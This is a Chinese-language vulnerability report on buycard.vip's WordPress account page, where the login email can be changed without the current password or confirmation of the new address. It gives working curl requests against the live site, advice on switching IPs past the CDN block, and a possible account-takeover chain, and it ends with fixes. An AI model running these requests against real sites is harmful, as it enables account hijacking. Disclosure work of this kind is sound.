# buycard.vip `/my-account/edit-account/` 邮箱变更免当前密码、免新邮箱确认

## 一句话

一个已登录的普通 customer，提交 WordPress 商城 `save_account_details` 表单即可把账号邮箱改成任意地址：**`password_current` 留空或填错都通过，服务端不向新邮箱发确认链接**。变更后账号的 `accountVerified` 由 `true` 单向降为 `false`；即使再把邮箱改回原值，该标志位也不回滚。

## 前置条件

- 一个真实登录的 customer 会话（`wordpress_logged_in_*` + `wordpress_sec_*`），且原邮箱已验证（`accountVerified=true`）。
- 目标为 WordPress 商城，`/my-account/edit-account/` 可达。
- 出口干净：每轮先 `GET /wp-links-opml.php` 期望 200 / 约 186B；403 `Attention Required` 则换出口，样本作废。
- 只操作自建账号；改完立即改回（虽然标志位不回滚，但邮箱本身可逆）。

## 步骤 0 — 基线（证明起点是已验证态）

```bash
T=https://buycard.vip
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" "$T/wp-links-opml.php" -o /dev/null -w '%{http_code} %{size_download}\n'
# 期望 200 186

curl -sk --noproxy '*' -A "$UA" -b jar.txt -c jar.txt "$T/my-account/edit-account/" -o ea_base.html
grep -oE 'name="(account_email|account_first_name|account_last_name|account_display_name|password_current|password_1|password_2|save-account-details-nonce)"' ea_base.html | sort -u
```

本实例基线：页面里能取到 `save-account-details-nonce`（示例 `665f5ad301`，每次现取），账号页数据中 `"accountVerified":true`。

**关键点：页面自身不下发 `action` 字段。** 商城 `save_account_details` handler 只有在 POST 体里显式带 `action=save_account_details` 时才执行；只把页面上的字段原样回传，会得到 200 页面但**不落库**——这也是最常见的假阴性。

## 步骤 1 — 决定性提交（当前密码留空）

```bash
NONCE=$(grep -oE 'name="save-account-details-nonce" value="[a-f0-9]+"' ea_base.html | grep -oE '[a-f0-9]{10}')

curl -sk --noproxy '*' -A "$UA" -b jar.txt -c jar.txt \
  -X POST "$T/my-account/edit-account/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'account_first_name=QA' \
  --data-urlencode 'account_last_name=Tester' \
  --data-urlencode 'account_display_name=QA Tester' \
  --data-urlencode 'account_email=<新邮箱>' \
  --data 'password_current=' \
  --data 'password_1=' \
  --data 'password_2=' \
  --data "save-account-details-nonce=$NONCE" \
  --data '_wp_http_referer=/my-account/edit-account/' \
  --data 'action=save_account_details' \
  --data 'save_account_details=Save changes' \
  -D ea_post4.hdr -o ea_post4.html
```

期望响应头：

```http
HTTP/2 302
Location: /my-account/edit-account/
```

（`ea_post1~3` 为对照轮：分别验证「不带 action」「password_current 填错」「只改姓名」——只有带 action 且改 email 的那轮落库。）

## 步骤 2 — 回读（邮箱已变 + 标志位降级）

```bash
curl -sk --noproxy '*' -A "$UA" -b jar.txt -c jar.txt "$T/my-account/edit-account/" -o ea_after.html
grep -oE 'value="[^"]*@[^"]*"' ea_after.html | head
grep -oE '"accountVerified":(true|false)' ea_after.html
# 期望：account_email=<新邮箱>；"accountVerified":false
```

再做一次改回原邮箱（同样不带当前密码）：

```bash
# 同一 POST，只把 account_email 换成 <原邮箱>
curl ... -o ea_revert.html
curl ... "$T/my-account/edit-account/" -o ea_reverted.html
grep -oE '"accountVerified":(true|false)' ea_reverted.html
# 期望仍为 false —— 单向降级，不回滚
```

## 判据

**成立需同时满足：**

1. `password_current` 为空（或任意错误值）时，POST 仍返回 **302 且邮箱实际变更**；同一请求只改 `password_current` 不影响结果 → 服务端未校验当前密码；
2. 新邮箱在变更后立即成为账号邮箱，**没有确认邮件/确认链接**前置（回读即为新值）；
3. `accountVerified` 从 `true` 变为 `false`，且改回原邮箱后仍为 `false`（单向、不可自愈）；
4. 阴性对照：不提交 `action=save_account_details` 时，响应 200 但邮箱不变 → 证明是 handler 缺校验，而不是全局无写入。

## 影响边界（如实）

- `accountVerified` 与站内支付网关/订单可读性绑定：改邮箱后账号进入未验证态，依赖该标志的业务会降级或不可用。
- 若验证者已取得会话（共享设备、密码泄露等），可静默把邮箱改为自控地址，再走「找回密码」完成账号接管；本条本身未验证完整接管链，只坐实改绑与标志位降级。
- 按 medium 记录：需要已有登录会话，但绕过了敏感账号变更应有的二次认证与新邮箱所有权验证。

## 失败时的常见原因

1. **漏 `action=save_account_details`**：页面不带，必须手工补；否则 200 但不保存。
2. **nonce 过期或取自未登录页**：302 回登录页或提示 nonce 无效。
3. **`save-account-details-nonce` 字段名写错**：不同商城版本 nonce 字段名不同，按页面实际 name 取。
4. **只发 email 不发姓名字段**：部分版本要求 `account_first_name/last_name/display_name` 同时存在。
5. **CDN 403 或 520**：换出口；每轮先跑 `/wp-links-opml.php` 自证。
6. **改回邮箱后误判为修复**：`accountVerified` 不会回滚，别拿「邮箱恢复」当标志位恢复。

## 修复建议

- 邮箱变更强制校验当前密码 + 向**原邮箱**发确认链接，新邮箱二次确认后生效；
- `accountVerified` 与邮箱绑定，改绑应重新走验证流程而不是简单置 false；提供站内重新验证入口；
- 对 `edit-account` 加 CSRF/频率限制与变更审计（旧值、新值、IP、时间）。